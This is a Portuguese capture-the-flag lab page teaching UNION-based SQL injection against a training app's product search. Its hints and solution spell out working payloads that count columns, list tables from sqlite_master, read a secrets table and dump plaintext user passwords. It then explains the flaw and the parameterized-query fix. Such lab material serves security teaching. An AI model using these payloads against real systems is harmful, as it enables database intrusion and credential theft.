# 02 · SQL Injection com UNION

**OWASP:** A03:2021 – Injection · **Dificuldade:** ⭐⭐ · **Flag:** escondida numa tabela do banco

## Objetivo
Usar a busca de produtos para ler dados de **outra tabela**.

## Onde olhar
`/busca?q=...`. Coloque uma `'` e leia o erro.

<details><summary>💡 Dica 1</summary>

`UNION SELECT` junta o resultado de duas consultas, desde que as duas tenham o **mesmo número de colunas**. Descubra quantas colunas a busca retorna testando `' UNION SELECT 1 --`, `' UNION SELECT 1,2 --` e assim por diante.
</details>

<details><summary>💡 Dica 2</summary>

No SQLite, a tabela `sqlite_master` lista todas as tabelas e o SQL que criou cada uma:
`' UNION SELECT 1, name, sql, 0 FROM sqlite_master --`
</details>

<details><summary>✅ Solução</summary>

1. São 4 colunas: `' UNION SELECT 1,2,3,4 --`
2. Listar as tabelas: `' UNION SELECT 1, name, sql, 0 FROM sqlite_master --` mostra a tabela `segredos`.
3. Ler a tabela: `' UNION SELECT id, nome, valor, 0 FROM segredos --`

Bônus: `' UNION SELECT id, usuario, senha, 0 FROM usuarios --` vaza todas as senhas, que estão em texto puro.
</details>

## Por que acontece
Mesmo erro do desafio 01 (`[VULN-2]`), agora numa consulta que **mostra o resultado na tela**. Além disso, a mensagem de erro detalhada ajuda o atacante a montar a injeção.

## Como corrigir (`[FIX-2]`)
Consulta parametrizada (`LIKE ?`) e mensagem de erro genérica. Também vale dar ao usuário do banco só as permissões necessárias.
